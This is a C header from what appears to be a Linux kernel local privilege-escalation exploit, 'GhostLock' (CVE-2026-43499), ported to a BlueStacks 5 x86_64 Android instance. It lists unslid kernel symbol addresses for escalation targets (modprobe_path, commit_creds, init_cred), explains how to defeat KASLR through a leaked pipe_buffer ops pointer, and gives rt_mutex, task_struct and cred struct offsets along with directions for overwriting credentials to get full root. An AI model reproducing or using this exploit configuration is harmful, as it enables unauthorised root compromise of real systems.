/* target_bs_pie64.h
 * GhostLock (CVE-2026-43499) x86_64 port target: BlueStacks 5 Pie64 instance.
 * Kernel: Linux 4.19.195 x86_64 (BlueStacks build 2025-11-24), SELinux Disabled,
 *         nosmap nosmep, KASLR on. Host CPU: AMD.
 *
 * ALL VALUES HERE ARE DERIVED, NOT COPIED FROM THE PIXEL TARGETS:
 *   - *_UNSLID symbol addresses: from recovered kallsyms (work/kernel/symbols.txt),
 *     verified against the vmlinux image. Add the runtime KASLR text slide to use.
 *   - struct field offsets: reverse-derived by disassembling the live-kernel
 *     functions in work/kernel/vmlinux.sym.elf (commit_creds, task_blocks_on_rt_mutex,
 *     rt_mutex_init_waiter, rt_mutex_enqueue). See NOTES.md for the derivation trail.
 *
 * KASLR: there is no free text-pointer leak at runtime (dmesg ring buffer is
 * Android-overwritten; kptr_restrict=2; perf_event_paranoid=3). The slide is
 * recovered from the bug's own read-back: leak anon_pipe_buf_ops out of a
 * reclaimed pipe_buffer and subtract ANON_PIPE_BUF_OPS_UNSLID.
 */
#ifndef TARGET_BS_PIE64_H
#define TARGET_BS_PIE64_H

#define BUILD_LABEL "bluestacks_pie64_4.19.195_x86_64"

/* ---- link base of the vmlinux image (x86_64 kernel text, pre-KASLR) ---- */
#define KIMAGE_TEXT_BASE   0xffffffff81000000ULL

/* ---- unslid symbol addresses (from recovered kallsyms) ----
 * runtime address = UNSLID + text_slide  (text_slide = leaked - unslid) */
#define ANON_PIPE_BUF_OPS_UNSLID    0xffffffff81e290c0ULL  /* d anon_pipe_buf_ops  (KASLR anchor) */
#define DEFAULT_PIPE_BUF_OPS_UNSLID 0xffffffff81e2a740ULL  /* D default_pipe_buf_ops */
#define NOOP_LLSEEK_UNSLID          0xffffffff812610b0ULL  /* T noop_llseek */

/* escalation targets */
#define MODPROBE_PATH_UNSLID        0xffffffff8223e620ULL  /* D modprobe_path  (data-only root) */
#define POWEROFF_CMD_UNSLID         0xffffffff8223e060ULL  /* D poweroff_cmd   (alt usermodehelper) */
#define CORE_PATTERN_UNSLID         0xffffffff82267780ULL  /* D core_pattern   (alt usermodehelper) */
#define COMMIT_CREDS_UNSLID         0xffffffff81111b40ULL  /* T commit_creds   (ret2usr escalation) */
#define PREPARE_KERNEL_CRED_UNSLID  0xffffffff81111f70ULL  /* T prepare_kernel_cred */
#define INIT_CRED_UNSLID            0xffffffff8223dfa0ULL  /* D init_cred      (commit_creds(&init_cred)) */
#define INIT_TASK_UNSLID            0xffffffff822147c0ULL  /* D init_task */

/* futex / rt_mutex path (for reference / sanity, unslid) */
#define REMOVE_WAITER_UNSLID        0xffffffff8113a0e0ULL
#define FUTEX_REQUEUE_UNSLID        0xffffffff81171bb0ULL
#define FUTEX_LOCK_PI_UNSLID        0xffffffff81172710ULL

/* ---- x86_64 memory map (BlueStacks 4.19; physmap NON-randomized, std bases;
 * confirmed via oops leaks ffff8882.. heap / GS ffff88821b88.. / ffffc900 stack) ---- */
#define P0_DIRECT_MAP_BASE          0xffff888000000000ULL  /* page_offset_base (std) */
#define P0_DIRECT_MAP_END           0xffffc88000000000ULL
#define P0_VMEMMAP_START            0xffffea0000000000ULL  /* vmemmap_base (std) */
#define KS_IDENTITY_START           0xffff888000000000ULL  /* KernelSnitch x86 IDENTITY_START */
#define KS_IDENTITY_END             0xffffc88000000000ULL

/* ---- confirmed kernel symbols (UNSLID = KIMAGE_TEXT_BASE + off). All present on
 * this 4.19 x86_64 build; every reference-target symbol has a counterpart. ---- */
/* ashmem misc-device fops gadget */
#define ASHMEM_FOPS_UNSLID          0xffffffff81ec29e0ULL  /* d ashmem_fops */
#define ASHMEM_MISC_UNSLID          0xffffffff822cab20ULL  /* d ashmem_misc (miscdevice) */
#define ASHMEM_MISC_FOPS_UNSLID     0xffffffff822cab30ULL  /* &ashmem_misc + miscdevice.fops(0x10) VERIFIED via misc_open: mov r15,[misc+0x10]; mov [file+0x28],r15; fops->open@0x68 */
#define ASHMEM_IOCTL_UNSLID         0xffffffff81700570ULL
#define ASHMEM_COMPAT_IOCTL_UNSLID  0xffffffff81700c30ULL
#define ASHMEM_MMAP_UNSLID          0xffffffff816ffed0ULL
#define ASHMEM_OPEN_UNSLID          0xffffffff81700360ULL
#define ASHMEM_RELEASE_UNSLID       0xffffffff816ffe30ULL
#define ASHMEM_SHOW_FDINFO_UNSLID   0xffffffff816ffd20ULL
#define ASHMEM_LLSEEK_UNSLID        0xffffffff817002b0ULL
#define ASHMEM_READ_ITER_UNSLID     0xffffffff817001f0ULL
/* configfs RW gadgets — 4.19 uses bin_file (NOT *_iter variants of the 6.x ref) */
#define CONFIGFS_READ_BIN_FILE_UNSLID  0xffffffff812efb00ULL
#define CONFIGFS_WRITE_BIN_FILE_UNSLID 0xffffffff812ef9c0ULL
#define GENERIC_FILE_SPLICE_READ_UNSLID 0xffffffff81296a60ULL  /* 4.19 has no copy_splice_read */
/* slab */
#define KMALLOC_CACHES_UNSLID       0xffffffff82101ee0ULL
/* KASLR boot_id slide anchors (slide.c trick) — all present on 4.19 */
#define LOGGERS_UNSLID              0xffffffff82318660ULL  /* d loggers[] (nf_loggers) */
#define NFULNL_LOGGER_UNSLID        0xffffffff82318740ULL  /* d nfulnl_logger */
#define SYSCTL_BOOTID_UNSLID        0xffffffff824bd100ULL  /* d sysctl_bootid (random boot_id buffer) */
#define PROC_DO_UUID_UNSLID         0xffffffff8153c0b0ULL  /* T proc_do_uuid */
/* task groups / selinux (SELinux runtime-DISABLED here -> skip cred->security patch) */
#define ROOT_TASK_GROUP_UNSLID      0xffffffff82478000ULL
#define SELINUX_STATE_UNSLID        0xffffffff824ae340ULL  /* present but unused (disabled) */
/* accessors used to derive struct offsets by disassembly */
#define MISC_REGISTER_UNSLID        0xffffffff8153f880ULL
#define PIPE_WRITE_UNSLID           0xffffffff8126d000ULL
#define PIPE_READ_UNSLID            0xffffffff8126d430ULL
#define SYS_GETUID_UNSLID           0xffffffff811033d0ULL

/* ---- percpu: current task_struct ---- */
#define CURRENT_TASK_GS_OFF         0x14e00   /* mov r,gs:[0x14e00] in commit_creds */

/* ---- struct rt_mutex_waiter (4.19 x86_64, no DEBUG_RT_MUTEXES, no wake_state) ----
 * derived: rt_mutex_init_waiter / task_blocks_on_rt_mutex / rt_mutex_enqueue */
#define WAITER_TREE_ENTRY_OFF       0x00   /* struct rb_node (24 bytes) */
#define WAITER_PI_TREE_ENTRY_OFF    0x18   /* struct rb_node (24 bytes) */
#define WAITER_TASK_OFF             0x30   /* struct task_struct * */
#define WAITER_LOCK_OFF             0x38   /* struct rt_mutex * */
#define WAITER_PRIO_OFF             0x40   /* int */
#define WAITER_DEADLINE_OFF         0x48   /* u64 */
#define WAITER_SIZE                 0x50

/* ---- struct task_struct (4.19.195 x86_64) ----
 * PI offsets DERIVED from rt_mutex_adjust_prio_chain @0xffffffff81139c20 disasm:
 *   lea [rbx+0x7e4]=&pi_lock(raw_spinlock); mov [rbx+0x808]=pi_blocked_on;
 *   [rbx+0x7f0]=pi_waiters.rb_root, [rbx+0x7f8]=pi_waiters.rb_leftmost (rb_root_cached);
 *   [rbx+0x64]=prio; [rbx+0x358]=dl.deadline. */
#define TASK_USAGE_OFF              0x20   /* refcount_t usage; lock inc [rbx+0x20]=get_task_struct */
#define TASK_PRIO_OFF               0x64   /* int prio */
#define TASK_DL_DEADLINE_OFF        0x358  /* u64 dl.deadline */
#define TASK_PI_LOCK_OFF            0x7e4  /* raw_spinlock_t pi_lock */
#define TASK_PI_WAITERS_ROOT_OFF    0x7f0  /* struct rb_root_cached pi_waiters.rb_root */
#define TASK_PI_WAITERS_LEFTMOST_OFF 0x7f8 /* .rb_leftmost */
#define TASK_PI_BLOCKED_ON_OFF      0x808  /* struct rt_mutex_waiter *pi_blocked_on */
#define TASK_REAL_CRED_OFF          0x710  /* const struct cred * */
#define TASK_CRED_OFF               0x718  /* const struct cred * */

/* ---- struct rt_mutex (4.19 x86_64) — from adjust_prio_chain + rt_mutex layout ----
 *   wait_lock@0x00 (raw_spinlock), waiters.rb_root@0x08, waiters.rb_leftmost@0x10,
 *   owner@0x18 (low bits: RT_MUTEX_HAS_WAITERS=1). Matches fake_lock template. */
#define RTMUTEX_WAIT_LOCK_OFF       0x00
#define RTMUTEX_WAITERS_ROOT_OFF    0x08
#define RTMUTEX_WAITERS_LEFTMOST_OFF 0x10
#define RTMUTEX_OWNER_OFF           0x18
/* dequeue that performs the attacker write = rb_erase_cached(&waiter->tree_entry,
 * &lock->waiters) @0xffffffff81927080; prio step rt_mutex_setprio @0xffffffff8111ca00 */

/* ---- struct cred (4.19 x86_64, no DEBUG_CREDENTIALS: usage at 0) ---- */
#define CRED_USAGE_OFF              0x00   /* atomic_t */
#define CRED_UID_OFF                0x04   /* kuid_t uid; then gid/suid/sgid/euid/egid/fsuid/fsgid */
#define CRED_GID_OFF                0x08
#define CRED_EUID_OFF               0x14
#define CRED_FSUID_OFF              0x1c
#define CRED_FSGID_OFF              0x20
#define CRED_SECUREBITS_OFF         0x24
#define CRED_CAP_INHERITABLE_OFF    0x28   /* kernel_cap_t (8 bytes each): inh/perm/eff/bset/ambient */
#define CRED_CAP_PERMITTED_OFF      0x30
#define CRED_CAP_EFFECTIVE_OFF      0x38
#define CRED_CAP_BSET_OFF           0x40
#define CRED_CAP_AMBIENT_OFF        0x48
#define CRED_USER_OFF               0x80   /* struct user_struct * */
/* zero CRED_UID_OFF..CRED_FSGID_OFF (8 u32s) + set the 5 cap words = full root */

/* ---- struct pipe_buffer (4.19 x86_64, generic) ---- */
#define PIPE_BUFFER_SIZE            0x28
#define PIPE_BUF_PAGE_OFF           0x00   /* struct page * */
#define PIPE_BUF_OFFSET_OFF         0x08   /* unsigned int */
#define PIPE_BUF_LEN_OFF            0x0c   /* unsigned int */
#define PIPE_BUF_OPS_OFF            0x10   /* const struct pipe_buf_operations * (leak/overwrite) */
#define PIPE_BUF_FLAGS_OFF          0x18   /* unsigned int */
#define PIPE_BUF_PRIVATE_OFF        0x20   /* unsigned long */

#endif /* TARGET_BS_PIE64_H */
